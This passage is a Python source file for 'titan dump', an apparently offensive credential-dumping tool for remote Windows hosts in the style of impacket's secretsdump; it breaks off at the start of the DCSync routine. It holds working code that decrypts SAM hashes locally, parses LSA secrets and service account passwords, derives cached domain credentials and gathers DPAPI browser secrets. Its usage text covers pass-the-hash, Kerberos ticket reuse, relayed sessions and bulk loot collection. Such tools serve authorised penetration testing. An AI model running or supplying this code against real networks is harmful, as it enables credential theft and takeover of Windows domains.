#!/usr/bin/env python3
"""
titan dump — secretsdump-style credential dumping via Titanis

Dumps SAM hashes, LSA secrets, cached domain credentials (DCC2), and
NTDS domain hashes (DCSync) from remote Windows hosts using Titanis
Reg, Dsrep, and Ldap binaries.

Also supports DPAPI credential dumping (Chrome, Edge, Credential Manager)
using Titanis Smb2Client for file collection and built-in crypto for decryption.

Remote Registry is started automatically if stopped/disabled and restored to
its original state on completion.

Usage:
    titan dump DOMAIN/user:'password'@192.168.1.10
    titan dump -u user -d domain -p password -t 192.168.1.10
    titan dump -u user -d domain --hash <NT> -t host
    titan dump -u user -d domain -hashes <NT> -t host

  Kerberos / ccache (RBCD, S4U2Proxy, etc.):
    KRB5CCNAME=Administrator.ccache titan dump -k -no-pass -t host
    titan dump -k --ccache Administrator.ccache -t host
    titan dump -u user -d domain --aes-key <hex> -dc-ip dc01.domain.local -t host

  SMB relay / ntlmrelayx --socks:
    proxychains titan dump -u administrator -d DOMAIN --no-pass -t 192.168.1.10
    proxychains titan dump -u administrator -d DOMAIN --no-pass --ntds -t dc01.domain.local

  Bulk / output:
    titan dump -u user -d domain -p password -f hosts.txt -o /path/to/loot/
    titan dump -u user -d domain -p password -dc-ip dc01.domain.local --ntds -t dc01
    titan dump -u user -d domain -p password -dc-ip dc01 -just-dc-user Administrator -t dc01
    titan dump -u Administrator -d CORP -p pass --dpapi -t 192.168.1.10
"""

import argparse
import base64
import csv
import hashlib
import hmac
import io
import json
import os
import re
import shutil
import sqlite3
import struct
import subprocess
import sys
import tempfile
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.backends import default_backend

from titanlib.common import (find_binary, make_env, run as _common_run,
                             add_auth_args, auth_args, apply_target_string,
                             validate_auth, parse_titanis_json)


def _md4(data: bytes) -> str:
    """MD4 hex digest — falls back through multiple providers on OpenSSL 3.x."""
    try:
        return hashlib.new('md4', data).hexdigest()
    except ValueError:
        pass
    try:
        from impacket.crypto import MD4
        return MD4.new(data).hexdigest()
    except Exception:
        pass
    try:
        from Cryptodome.Hash import MD4
        return MD4.new(data).hexdigest()
    except Exception:
        pass
    from Crypto.Hash import MD4
    return MD4.new(data).hexdigest()

try:
    from impacket.dpapi import MasterKeyFile as _MKFile, MasterKey as _MK, DPAPI_BLOB as _DBlob
    _HAS_IMPACKET_DPAPI = True
except ImportError:
    _HAS_IMPACKET_DPAPI = False

# Titanis binary paths — resolved once at import time
REG_BIN   = find_binary('Reg')
DSREP_BIN = find_binary('Dsrep')
LDAP_BIN  = find_binary('Ldap')
SMB_BIN   = find_binary('Smb2Client')
WMI_BIN   = find_binary('Wmi')

EMPTY_LM = 'aad3b435b51404eeaad3b435b51404ee'
EMPTY_NT = '31d6cfe0d16ae931b73c59d7e0c089c0'

_CALG_3DES    = 0x6603
_CALG_AES_256 = 0x6610
_CALG_SHA1    = 0x8004
_CALG_SHA_512 = 0x800E

_BUILTIN_ACCOUNTS = {
    'localsystem', 'localservice', 'networkservice',
    'nt authority\\localsystem', 'nt authority\\localservice',
    'nt authority\\networkservice',
}


# ── Argument parsing ──────────────────────────────────────────────────────────

def parse_args():
    p = argparse.ArgumentParser(
        prog='titan dump',
        description='titan dump — secretsdump-style credential dump via Titanis',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__.split('\n\n', 1)[1])

    # Menu order = order of use: target, credentials, Kerberos, what to dump, output.
    p.add_argument('target_string', nargs='?', metavar='[[domain/]user[:pass]@]host',
                   help='impacket-style target: everything in one string')
    tgt = p.add_argument_group('Target')
    tg = tgt.add_mutually_exclusive_group()
    tg.add_argument('-t', '--target', metavar='HOST',
                    help='target host (IP or FQDN; FQDN when using Kerberos)')
    tg.add_argument('-f', '--file', metavar='HOSTS_FILE', type=argparse.FileType('r'),
                    help='File of hosts (one per line; supports CIDR and dash ranges)')

    add_auth_args(p)

    what = p.add_argument_group(
        'What to dump',
        'Default (no flags): SAM + LSA. Combine flags as needed; -A takes everything.')
    what.add_argument('-A', '--all', '--dump-everything', action='store_true', dest='dump_everything',
                      help='SAM + LSA + DCC2 + DPAPI')
    what.add_argument('--sam',   action='store_true', help='SAM hashes (local accounts)')
    what.add_argument('--lsa',   action='store_true', help='LSA secrets + service accounts')
    what.add_argument('--cache', action='store_true', help='DCC2 cached domain credentials')
    what.add_argument('--dpapi', action='store_true',
                      help='DPAPI credentials (Chrome/Edge/Brave passwords+cookies, WiFi PSKs, '
                           'Azure WAM tokens, RDCMan creds, CredMan, SCCM) via Smb2Client + WMI — no LSASS touch')
    what.add_argument('--ntds', action='store_true',
                      help='DCSync — dump NTDS via MS-DRSR from the DC (-t DC, -dc-ip DC)')
    what.add_argument('-just-dc-user', '--just-dc-user', metavar='USER', dest='just_dc_user',
                      help='DCSync only this user (implies --ntds)')
    what.add_argument('--backupkey', action='store_true',
                      help='DPAPI domain backup key from the DC (saved as PEM for --dpapi)')
    # Legacy / internal switches (kept for backwards compat)
    what.add_argument('--no-sam',   action='store_true', help=argparse.SUPPRESS)
    what.add_argument('--no-lsa',   action='store_true', help=argparse.SUPPRESS)
    what.add_argument('--no-cache', action='store_true', help=argparse.SUPPRESS)
    what.add_argument('--backupkey-out', metavar='FILE', help=argparse.SUPPRESS)
    what.add_argument('--dpapi-backupkey', metavar='FILE', help=argparse.SUPPRESS)
    what.add_argument('--dpapi-no-system', action='store_true', help=argparse.SUPPRESS)
    what.add_argument('--just-dc-ntlm', action='store_true', help=argparse.SUPPRESS)
    what.add_argument('--no-dn', action='store_true', help=argparse.SUPPRESS)

    out = p.add_argument_group('Output')
    out.add_argument('-o', '--output', '--output-dir', metavar='DIR', default=None,
                     dest='output_dir',
                     help='write per-host output files here')
    out.add_argument('-j', '--threads', metavar='N', type=int, default=1,
                     help='parallel hosts for -f mode (default: 1)')
    out.add_argument('--timeout', metavar='SEC', type=float, default=3,
                     help='TCP connect timeout in seconds (default: 3)')
    out.add_argument('-v', '--verbose', action='store_true',
                     help='show every Titanis command line and its stderr')

    args = p.parse_args()

    apply_target_string(args)

    if args.just_dc_ntlm or args.just_dc_user:
        args.ntds = True

    if args.dump_everything:
        args.sam   = True
        args.lsa   = True
        args.cache = True
        args.dpapi = True

    if not args.ntds and not any([args.sam, args.lsa, args.cache, args.dpapi]):
        args.sam = True
        args.lsa = True

    if args.no_sam:   args.sam   = False
    if args.no_lsa:   args.lsa   = False
    if args.no_cache: args.cache = False

    if not (args.target or args.file):
        p.error('target is required (-t, -f, or target string)')

    if getattr(args, 'kerberos', False) and getattr(args, 'ticket_cache', None) \
            and not os.path.isfile(args.ticket_cache):
        p.error(f'ccache file not found: {args.ticket_cache}\n'
                f'  Run getST.py -spn cifs/<target> ... to obtain a service ticket')

    validate_auth(args, p)

    if args.ntlm_hash and ':' in args.ntlm_hash:
        args.ntlm_hash = args.ntlm_hash.split(':', 1)[1]

    return args




# ── Subprocess wrappers ───────────────────────────────────────────────────────

def _run(binary, subcmd, auth, extra, verbose=False, timeout=90, **kw):
    return _common_run(binary, subcmd, auth, extra, verbose, timeout, **kw)

def _reg(subcmd, auth, host, extra, verbose=False, timeout=90):
    return _run(REG_BIN, subcmd, auth, [host] + extra, verbose, timeout)[0]


class _RegAccess:
    """How the remote registry on one host accepts our reads, learned by retry. A backup-restore open
    (-BackupSemantics) is refused on some builds while a plain read works, and the reverse on others;
    the named pipe can also carry a different token than RPC-over-TCP. Binds are made at packet privacy
    (-EncryptRpc), like impacket's registry client: a registry service may only impersonate privacy-level
    binds, and an integrity-level bind then reads the registry as a non-admin. ``flags`` is what last worked."""
    def __init__(self, force_smb=False):
        self.flags = ['-BackupSemantics', '-EncryptRpc'] + (['-PreferSmb'] if force_smb else [])
        self.announced = False
        self.last_error = ''

    def read(self, subcmd, auth, host, extra, verbose=False):
        backup, smb = '-BackupSemantics' in self.flags, '-PreferSmb' in self.flags
        variants = []
        for b in (backup, not backup):
            for s in (smb, not smb):
                v = (['-BackupSemantics'] if b else []) + (['-PreferSmb'] if s else []) + ['-EncryptRpc']
                if v not in variants:
                    variants.append(v)
        variants.append([f for f in variants[0] if f != '-EncryptRpc'])   # last resort: an integrity-level bind
        out = ''
        for i, v in enumerate(variants):
            out, _rc, err = _run(REG_BIN, subcmd, auth, [host] + v + extra,
                                 verbose=verbose, with_stderr=True)
            if out.strip():
                if i and not self.announced:
                    print(f'[*] {host}: registry reads use {" ".join(v) or "plain opens"}'
                          f' ({" ".join(variants[0]) or "plain opens"} was refused)', file=sys.stderr)
                    self.announced = True
                self.flags = v
                return out
            if i == 0:
                self.last_error = next((l.strip() for l in (err or '').splitlines()
                                        if 'Exception' in l or 'ERROR_' in l), '')
                if 'ACCESS_DENIED' not in self.last_error:
                    return out        # not a permission problem: the other doors will not help
        return out


_REG_ACCESS = {}


def _reg_access(host, force_smb=False):
    a = _REG_ACCESS.get(host)
    if a is None:
        a = _REG_ACCESS[host] = _RegAccess(force_smb)
    elif force_smb and '-PreferSmb' not in a.flags:
        a.flags.append('-PreferSmb')
    return a


def _reg_read(subcmd, auth, host, extra, verbose=False, force_smb=False):
    """Reg subcommand on one host with the open mode that works there (see _RegAccess); returns stdout."""
    return _reg_access(host, force_smb).read(subcmd, auth, host, extra, verbose)

def _ldap(subcmd, auth, host, extra, verbose=False, timeout=60):
    return _run(LDAP_BIN, subcmd, auth, [host] + extra, verbose, timeout)[0]

def _dsrep(subcmd, auth, extra, verbose=False, timeout=300):
    return _run(DSREP_BIN, subcmd, auth, extra, verbose, timeout)

def _smb(subcmd, auth, extra, verbose=False, timeout=120):
    return _run(SMB_BIN, subcmd, auth, extra, verbose, timeout)


# ── Crypto helpers ────────────────────────────────────────────────────────────

def _aes128_cbc(key, iv, data):
    pad = (16 - len(data) % 16) % 16
    c = Cipher(algorithms.AES(key), modes.CBC(iv), backend=default_backend())
    dec = c.decryptor()
    return dec.update(data + b'\x00' * pad) + dec.finalize()


def _pad4(n):
    return n + (n & 3) if (n & 3) else n


def _utf16(hex_str):
    try:
        raw = bytes.fromhex(hex_str)
        return raw.decode('utf-16-le').rstrip('\x00')
    except Exception:
        return None


# ── DPAPI crypto ──────────────────────────────────────────────────────────────

def _guid_bytes_to_str(b: bytes) -> str:
    """16-byte Windows mixed-endian GUID → canonical lowercase string."""
    d1 = struct.unpack_from('<I', b, 0)[0]
    d2 = struct.unpack_from('<H', b, 4)[0]
    d3 = struct.unpack_from('<H', b, 6)[0]
    d4 = b[8:16].hex()
    return f'{d1:08x}-{d2:04x}-{d3:04x}-{d4[:4]}-{d4[4:]}'


def _mk_decrypt_file(data: bytes, key: bytes) -> tuple:
    """Decrypt a Windows masterkey file using impacket.
    Returns (guid_str, masterkey_bytes) or (guid_str, None) on failure."""
    try:
        mkf = _MKFile(data)
        guid_raw = data[12:84]
        guid = guid_raw.decode('utf-16-le').rstrip('\x00').lower()
        mk_len = mkf['MasterKeyLen']
        if mk_len == 0:
            return guid, None
        mk_data = data[len(mkf):len(mkf) + mk_len]
        mk = _MK(mk_data)
        result = mk.decrypt(key)
        return guid, result
    except Exception:
        return '', None


def _derive_user_keys(sid: str, nt_bytes: bytes) -> list:
    """Derive DPAPI masterkey decryption keys from NT hash + user SID.

    Mirrors dploot's deriveKeysFromUserkey().
    """
    z_sid = (sid + '\0').encode('utf-16-le')
    sid_bytes = sid.encode('utf-16-le')

    key1 = hmac.new(nt_bytes, z_sid, 'sha1').digest()
    keys = [key1]

    if len(nt_bytes) != 20:
        tmp = hashlib.pbkdf2_hmac('sha256', nt_bytes, sid_bytes, 10000)
        tmp2 = hashlib.pbkdf2_hmac('sha256', tmp, sid_bytes, 1)[:16]
        key2 = hmac.new(tmp2, z_sid, 'sha1').digest()[:20]
        keys.insert(0, key2)

    return keys


def _derive_password_keys(sid: str, password: str) -> list:
    """Derive DPAPI masterkey decryption keys from plaintext password + SID.

    Mirrors dploot's deriveKeysFromUser(). Adds the SHA1(password) path
    that deriveKeysFromUserkey() cannot compute from just the NT hash.
    """
    pw_utf16 = password.encode('utf-16-le')
    z_sid = (sid + '\0').encode('utf-16-le')
    sid_bytes = sid.encode('utf-16-le')

    pw_sha1 = hashlib.sha1(pw_utf16).digest()
    pw_md4 = bytes.fromhex(_md4(pw_utf16))

    key1 = hmac.new(pw_sha1, z_sid, 'sha1').digest()
    key2 = hmac.new(pw_md4, z_sid, 'sha1').digest()
    tmp = hashlib.pbkdf2_hmac('sha256', pw_md4, sid_bytes, 10000)
    tmp2 = hashlib.pbkdf2_hmac('sha256', tmp, sid_bytes, 1)[:16]
    key3 = hmac.new(tmp2, z_sid, 'sha1').digest()[:20]

    return [key3, key1, key2]


def _blob_parse(data: bytes) -> dict:
    """Parse a DPAPI blob header for mk_guid (fallback display)."""
    try:
        off = 4 + 16 + 4
        mk_guid = _guid_bytes_to_str(data[off:off + 16])
        return {'mk_guid': mk_guid}
    except Exception:
        return None


def _blob_decrypt(blob_data: bytes, masterkeys: dict) -> bytes:
    """Decrypt a DPAPI blob using impacket's DPAPI_BLOB class."""
    if not _HAS_IMPACKET_DPAPI:
        return None
    try:
        blob = _DBlob(blob_data)
        from binascii import hexlify
        guid_hex = hexlify(blob['GuidMasterKey']).decode()
        guid = (f'{guid_hex[6:8]}{guid_hex[4:6]}{guid_hex[2:4]}{guid_hex[0:2]}-'
                f'{guid_hex[10:12]}{guid_hex[8:10]}-{guid_hex[14:16]}{guid_hex[12:14]}-'
                f'{guid_hex[16:20]}-{guid_hex[20:]}')
        mk = masterkeys.get(guid)
        if not mk:
            return None
        result = blob.decrypt(mk)
        return result
    except Exception:
        return None


# ── SYSKEY ────────────────────────────────────────────────────────────────────

def _syskey_from_output(raw):
    for row in csv.DictReader(io.StringIO(raw)):
        val = row.get('Chars', '').strip().strip('"')
        if len(val) == 32 and all(c in '0123456789abcdefABCDEF' for c in val):
            return val
    for line in raw.splitlines():
        val = line.strip().strip('"')
        if len(val) == 32 and all(c in '0123456789abcdefABCDEF' for c in val):
            return val
    return '(not retrieved)'


# ── SAM hashes ────────────────────────────────────────────────────────────────

def _dump_sam_native(host, auth, out, verbose=False):
    """Reg dumpsam: Titanis reads and decrypts the SAM itself. Needs the backup-restore open on some builds
    and plain on others - _RegAccess learns which. Returns {user: nt_hash}; empty when dumpsam gave nothing."""
    raw = _reg_read('dumpsam', auth, host, ['-ConsoleOutputStyle', 'Csv'], verbose=verbose)
    hashes = {}
    for row in csv.DictReader(io.StringIO(raw)):
        user = (row.get('AccountName') or '').strip()
        rid  = (row.get('Rid') or '').replace(',', '').strip()
        nt   = (row.get('NtlmHashText') or '').strip().lower()
        if user and rid:
            nt = nt or EMPTY_NT
            out.append(f'{user}:{rid}:{EMPTY_LM}:{nt}:::')
            hashes[user.lower()] = nt
    if verbose:
        print(f'  [dbg] dumpsam: {len(hashes)} accounts', file=sys.stderr)
    return hashes


def _dump_sam(host, auth, syskey_hex, out, verbose=False):
    """SAM hashes: Titanis dumpsam first; if it yields nothing (a Titanis NullRef on 2012R2), read the raw
    F/V values via Reg and decrypt locally. Works across all OS versions."""
    out.append(f'\n[*] SAM Hashes ({host})')
    out.append('-' * 60)
    hashes = _dump_sam_native(host, auth, out, verbose)
    if hashes:
        return hashes

    if not syskey_hex or syskey_hex == '(not retrieved)':
        print('  [!] SAM decrypt needs syskey', file=sys.stderr)
        return {}

    bootkey = bytes.fromhex(syskey_hex)

    # Step 1: Read SAM domain F value (contains encrypted domain key)
    f_raw = _reg_read('list', auth, host,
                      [r'HKLM\SAM\SAM\Domains\Account',
                       '-IncludeData', '-ConsoleOutputStyle', 'Csv'],
                      verbose=verbose)
    f_hex = None
    for row in csv.DictReader(io.StringIO(f_raw)):
        name = (row.get('Name') or row.get('ValueName') or '').strip()
        if name.upper() == 'F':
            f_hex = (row.get('BytesAsHexString') or row.get('Data')
                     or row.get('Value') or '').strip()
            break
    if not f_hex:
        if verbose:
            print(f'  [dbg] SAM F value not found in list output', file=sys.stderr)
            for i, line in enumerate(f_raw.splitlines()[:5]):
                print(f'  [dbg] F-list line {i}: {line[:120]}', file=sys.stderr)
        print('  [!] SAM: could not read domain F value', file=sys.stderr)
        return {}
    f_value = bytes.fromhex(f_hex)

    # Step 2: Derive the hashed bootkey from SAM F value
    hashed_bootkey = _sam_hashed_bootkey(f_value, bootkey)
    if not hashed_bootkey:
        print('  [!] SAM: could not derive hashed bootkey', file=sys.stderr)
        return {}
    if verbose:
        print(f'  [dbg] hashed bootkey: {hashed_bootkey.hex()[:16]}...',
              file=sys.stderr)

    # Step 3: List user RIDs under SAM\Users
    users_raw = _reg_read('list', auth, host,
                          [r'HKLM\SAM\SAM\Domains\Account\Users',
                           '-ConsoleOutputStyle', 'Csv'],
                          verbose=verbose)
    rids = []
    for row in csv.DictReader(io.StringIO(users_raw)):
        key = (row.get('Name') or row.get('KeyName') or '').strip()
        if key and key.upper() != 'NAMES' and len(key) == 8:
            try:
                rid = int(key, 16)
                rids.append((rid, key))
            except ValueError:
                pass
    if verbose:
        print(f'  [dbg] found {len(rids)} user RIDs', file=sys.stderr)

    # Step 4: Read each user's V value and decrypt NT hash
    hashes = {}
    for rid, rid_hex in rids:
        v_raw = _reg_read('list', auth, host,
                          [rf'HKLM\SAM\SAM\Domains\Account\Users\{rid_hex}',
                           '-IncludeData', '-ConsoleOutputStyle', 'Csv'],
                          verbose=verbose)
        v_hex = None
        for row in csv.DictReader(io.StringIO(v_raw)):
            name = (row.get('Name') or row.get('ValueName') or '').strip()
            if name.upper() == 'V':
                v_hex = (row.get('BytesAsHexString') or row.get('Data')
                         or row.get('Value') or '').strip()
                break
        if not v_hex:
            continue

        v_value = bytes.fromhex(v_hex)
        user, nt_hash = _sam_decrypt_user(v_value, rid, hashed_bootkey, f_value)
        if user:
            nt_hex = nt_hash.hex() if nt_hash else EMPTY_NT
            out.append(f'{user}:{rid}:{EMPTY_LM}:{nt_hex}:::')
            hashes[user.lower()] = nt_hex

    return hashes


# ── SAM crypto (local decrypt) ────────────────────────────────────────────────

_SAM_QWERTY = b'!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%\0'
_SAM_NUMERIC = b'0123456789012345678901234567890123456789\0'
_SAM_AES_SALT_F = 'SAM_AESOOB_SALT_F'


def _sam_hashed_bootkey(f_value, bootkey):
    """Derive the hashed bootkey from SAM F value and syskey."""
    if len(f_value) < 0x70:
        return None

    revision = struct.unpack_from('<I', f_value, 0x68)[0]

    if revision == 1:
        # RC4 path (pre-Win10 1607)
        md5 = hashlib.md5()
        md5.update(f_value[0x70:0x80] + _SAM_QWERTY + bootkey + _SAM_NUMERIC)
        rc4_key = md5.digest()
        try:
            from cryptography.hazmat.decrepit.ciphers.algorithms import ARC4 as _ARC4
        except ImportError:
            _ARC4 = algorithms.ARC4
        cipher = Cipher(_ARC4(rc4_key), mode=None,
                        backend=default_backend())
        dec = cipher.decryptor()
        return dec.update(f_value[0x80:0xA0]) + dec.finalize()

    elif revision == 2:
        # AES-128-CBC path (Win10 1607+)
        iv = f_value[0x78:0x88]
        enc_data = f_value[0x88:0xA8]
        cipher = Cipher(algorithms.AES(bootkey), modes.CBC(iv),
                        backend=default_backend())
        dec = cipher.decryptor()
        return (dec.update(enc_data) + dec.finalize())[:32]

    return None


def _des_ecb_one_block(key_7, data_8):
    """Expand 7-byte key to 8-byte DES key and encrypt one block."""
    def _expand(k):
        return bytes([
            (k[0] >> 1),
            ((k[0] & 0x01) << 6) | (k[1] >> 2),
            ((k[1] & 0x03) << 5) | (k[2] >> 3),
            ((k[2] & 0x07) << 4) | (k[3] >> 4),
            ((k[3] & 0x0F) << 3) | (k[4] >> 5),
            ((k[4] & 0x1F) << 2) | (k[5] >> 6),
            ((k[5] & 0x3F) << 1) | (k[6] >> 7),
            (k[6] & 0x7F),
        ])
    exp = _expand(key_7)
    exp = bytes(((b << 1) & 0xFE) for b in exp)
    try:
        from cryptography.hazmat.decrepit.ciphers.algorithms import TripleDES as _3DES
    except ImportError:
        _3DES = algorithms.TripleDES
    cipher = Cipher(_3DES(exp + exp + exp[:8]),
                    modes.ECB(), backend=default_backend())
    dec = cipher.decryptor()
    return (dec.update(data_8) + dec.finalize())[:8]


def _rid_to_des_keys(rid):
    """Convert RID to two 7-byte DES keys for hash deobfuscation."""
    s1 = bytes([
        rid & 0xFF, (rid >> 8) & 0xFF, (rid >> 16) & 0xFF, (rid >> 24) & 0xFF,
        rid & 0xFF, (rid >> 8) & 0xFF, (rid >> 16) & 0xFF,
    ])
    s2 = bytes([
        (rid >> 24) & 0xFF, rid & 0xFF, (rid >> 8) & 0xFF, (rid >> 16) & 0xFF,
        (rid >> 24) & 0xFF, rid & 0xFF, (rid >> 8) & 0xFF,
    ])
    return s1, s2


def _sam_decrypt_user(v_value, rid, hashed_bootkey, f_value):
    """Decrypt a SAM user V value to extract username and NT hash."""
    if len(v_value) < 0xCC + 4:
        return None, None

    # V value offsets table starts at 0x0
    # Username offset/length at 0x0C
    name_off = struct.unpack_from('<I', v_value, 0x0C)[0] + 0xCC
    name_len = struct.unpack_from('<I', v_value, 0x10)[0]
    try:
        username = v_value[name_off:name_off + name_len].decode('utf-16-le')
    except Exception:
        return None, None

    # NT hash offset/length at 0xA8
    nt_off = struct.unpack_from('<I', v_value, 0xA8)[0] + 0xCC
    nt_len = struct.unpack_from('<I', v_value, 0xAC)[0]

    if nt_len == 0:
        return username, None

    nt_data = v_value[nt_off:nt_off + nt_len]
    if len(nt_data) < 4:
        return username, None

    nt_revision = struct.unpack_from('<H', nt_data, 2)[0]
    des_k1, des_k2 = _rid_to_des_keys(rid)

    if nt_revision == 1:
        # RC4-encrypted NT hash (pre-Win10 1607)
        if len(nt_data) < 20:
            return username, None
        enc_hash = nt_data[4:20]
        md5 = hashlib.md5()
        md5.update(hashed_bootkey[:16] + struct.pack('<I', rid) + b'NTPASSWORD\0')
        rc4_key = md5.digest()
        try:
            from cryptography.hazmat.decrepit.ciphers.algorithms import ARC4 as _ARC4
        except ImportError:
            _ARC4 = algorithms.ARC4
        cipher = Cipher(_ARC4(rc4_key), mode=None,
                        backend=default_backend())
        dec = cipher.decryptor()
        obfuscated = dec.update(enc_hash) + dec.finalize()
        nt_hash = (_des_ecb_one_block(des_k1, obfuscated[:8]) +
                   _des_ecb_one_block(des_k2, obfuscated[8:16]))
        return username, nt_hash

    elif nt_revision == 2:
        # AES-encrypted NT hash (Win10 1607+)
        if len(nt_data) < 24:
            return username, None
        iv = nt_data[8:24]
        enc_hash = nt_data[24:]
        try:
            cipher = Cipher(algorithms.AES(hashed_bootkey[:16]),
                            modes.CBC(iv), backend=default_backend())
            dec = cipher.decryptor()
            obfuscated = (dec.update(enc_hash) + dec.finalize())[:16]
            nt_hash = (_des_ecb_one_block(des_k1, obfuscated[:8]) +
                       _des_ecb_one_block(des_k2, obfuscated[8:16]))
            return username, nt_hash
        except Exception:
            return username, None

    return username, None


# ── DCC2 cache ────────────────────────────────────────────────────────────────

def _decrypt_dcc2(record, nlkm, iters=10240):
    if len(record) < 0x70:
        return None
    user_len       = struct.unpack_from('<H', record, 0x00)[0]
    domain_len     = struct.unpack_from('<H', record, 0x02)[0]
    dns_domain_len = struct.unpack_from('<H', record, 0x3C)[0]
    flags          = struct.unpack_from('<I', record, 0x30)[0]
    if user_len == 0 or not (flags & 1):
        return None
    iv = record[0x40:0x50]
    if iv == b'\x00' * 16:
        return None
    plain = _aes128_cbc(nlkm[:16], iv, record[0x60:])
    dcc1 = plain[:16]
    try:
        username = plain[0x48:0x48 + user_len].decode('utf-16-le').strip('\x00').lower()
    except Exception:
        return None
    if not username:
        return None
    pos = 0x48 + _pad4(user_len) + _pad4(domain_len)
    try:
        dns_domain = (plain[pos:pos + dns_domain_len].decode('utf-16-le').strip('\x00').lower()
                      if dns_domain_len else '')
    except Exception:
        dns_domain = ''
    dcc2 = hashlib.pbkdf2_hmac('sha1', dcc1, username.encode('utf-16-le'), iters, 16)
    return username, dns_domain, dcc2.hex()


def _dump_cache(hostname, raw_csv, nlkm_hex, out):
    if not nlkm_hex:
        return
    nlkm  = bytes.fromhex(nlkm_hex)
    iters = 10240
    for row in csv.DictReader(io.StringIO(raw_csv)):
        if row.get('Name', '').strip() == 'NL$IterationCount':
            try:
                val = int(row.get('Value', '0') or '0')
                iters = (val & 0xfffffc00) if val > 10240 else val * 1024
            except Exception:
                pass
            break
    creds = []
    for row in csv.DictReader(io.StringIO(raw_csv)):
        name    = row.get('Name', '').strip().upper()
        hex_val = row.get('BytesAsHexString', '').strip()
        if not name.startswith('NL$') or name in ('NL$CONTROL', 'NL$KM', 'NL$ITERATIONCOUNT'):
            continue
        if not hex_val or len(hex_val) < 192:
            continue
        try:
            rec = bytes.fromhex(hex_val)
        except ValueError:
            continue
        if len(rec) >= 0x50 and rec[0x40:0x50] == b'\x00' * 16:
            continue
        try:
            result = _decrypt_dcc2(rec, nlkm, iters)
            if result:
                creds.append(result)
        except Exception:
            pass
    if creds:
        out.append(f'\n[*] Cached Domain Credentials ({hostname})')
        out.append(f'    hashcat -m 2100 | john --format=mscash2')
        out.append('-' * 60)
        for username, dns_domain, dcc2_hex in creds:
            prefix = f'{dns_domain}/' if dns_domain else ''
            out.append(f'{prefix}{username}:$DCC2${iters}#{username}#{dcc2_hex}')


# ── Service account resolution ────────────────────────────────────────────────

def _resolve_service_account(svc_name, host, auth, verbose=False):
    key = rf'HKLM\SYSTEM\CurrentControlSet\Services\{svc_name}'
    raw = _reg_read('list', auth, host,
                    [key, '-IncludeData', '-ConsoleOutputStyle', 'Csv'],
                    verbose=verbose)
    if not raw:
        return None
    for row in csv.DictReader(io.StringIO(raw)):
        if row.get('Name', '').strip() == 'ObjectName':
            val = (row.get('Value', '') or '').strip()
            if val and val.lower() not in _BUILTIN_ACCOUNTS:
                return val
    return None


# ── LSA secrets ───────────────────────────────────────────────────────────────

def _dump_lsa(hostname, raw_csv, auth, out, verbose=False):
    """Parse LSA secrets. Returns (nlkm_hex, dpapi_system_hex)."""
    nlkm_hex         = None
    dpapi_system_hex = None
    lsa_lines        = []
    svc_creds        = []

    for row in csv.DictReader(io.StringIO(raw_csv)):
        name = row.get('Name', '').strip()
        cur  = (row.get('CurrentValueHex', '') or '').strip()
        old  = (row.get('OldValueHex',     '') or '').strip()
        if not name:
            continue

        if name == 'NL$KM':
            nlkm_hex = cur

        elif name == 'DPAPI_SYSTEM':
            dpapi_system_hex = cur
            if cur and len(cur) >= 88:
                blob = bytes.fromhex(cur)
                lsa_lines.append('DPAPI_SYSTEM')
                lsa_lines.append(f'  dpapi_machinekey: 0x{blob[4:24].hex()}')
                lsa_lines.append(f'  dpapi_userkey:    0x{blob[24:44].hex()}')

        elif name == '$MACHINE.ACC':
            if cur:
                nt = _md4(bytes.fromhex(cur))
                lsa_lines.append('$MACHINE.ACC')
                lsa_lines.append(f'  {nt}')
            if old and old != cur:
                lsa_lines.append(f'  (old) {_md4(bytes.fromhex(old))}')

        elif name.startswith('_SC_'):
            if not cur:
                continue
            pw     = _utf16(cur) or f'[hex] {cur}'
            pw_old = _utf16(old) if (old and old != cur) else None
            svc    = name[4:]
            acct   = _resolve_service_account(svc, hostname, auth, verbose)
            svc_creds.append((name, svc, acct, pw, pw_old))

        elif name == 'DefaultPassword':
            if cur:
                lsa_lines.append(f'DefaultPassword: {_utf16(cur) or cur}')

        elif name.startswith('L$'):
            pass

        else:
            if cur:
                lsa_lines.append(f'{name}: {cur}')

    if lsa_lines:
        out.append(f'\n[*] LSA Secrets ({hostname})')
        out.append('-' * 60)
        out.extend(lsa_lines)

    if svc_creds:
        out.append(f'\n[*] Service Account Credentials ({hostname})')
        out.append('-' * 60)
        for sc_name, svc, acct, pw, pw_old in svc_creds:
            out.append(sc_name)
            out.append(f'  Account:  {acct or "[unresolved]"}')
            out.append(f'  Password: {pw}')
            if pw_old:
                out.append(f'  (old):    {pw_old}')

    return nlkm_hex, dpapi_system_hex


# ── DCSync via Dsrep ──────────────────────────────────────────────────────────

def _build_domain_map(hostname, auth, verbose=False):
    raw = _ldap('query', auth, hostname,
                ['(|(objectClass=user)(objectClass=computer))',
                 '-OutputFields', 'sAMAccountName,', 'distinguishedName',
                 '-ConsoleOutputStyle', 'Csv'],
                verbose=verbose, timeout=120)
    domain_map = {}
    for row in csv.DictReader(io.StringIO(raw)):
        sam = row.get('sAMAccountName', '').replace('\x00', '').strip()
        dn  = row.get('distinguishedName', '').strip().strip('"')
        if sam and dn:
            parts = [c.strip()[3:] for c in dn.split(',') if c.strip().upper().startswith('DC=')]
            domain = '.'.join(parts)
            if domain:
                domain_map[sam.lower()] = domain
    return domain_map


def _parse_dsrep_json(raw):
    def _b64_to_hex(b64):
        try:
            return base64.b64decode(b64).hex()
        except Exception:
            return ''

    def _history_hashes(entries):
        result = []
        for e in (entries or []):
            h = _b64_to_hex(e.get('Bytes', '') if isinstance(e, dict) else e)
            if len(h) == 32:
                result.append(h)
        return result

    results = []
    for obj in parse_titanis_json(raw):
        sam = obj.get('sAMAccountName', '').replace('\x00', '').strip()
        if not sam:
            continue
        pwd = obj.get('unicodePwd')
        if not pwd:
            continue
        nt = _b64_to_hex(pwd.get('Bytes', '') if isinstance(pwd, dict) else pwd)
        if len(nt) != 32:
            continue
        sid_obj = obj.get('objectSid', {})
        rid = sid_obj.get('Rid', '') if isinstance(sid_obj, dict) else ''
        results.append({
            'sam':        sam,
            'rid':        rid,
            'nt':         nt,
            'nt_history': _history_hashes(obj.get('ntPwdHistory', [])),
            'lm_history': _history_hashes(obj.get('lmPwdHistory', [])),
        })
    return results


def _dump_ntds(hostname, args, auth, out, nt_hashes, verbose=False):
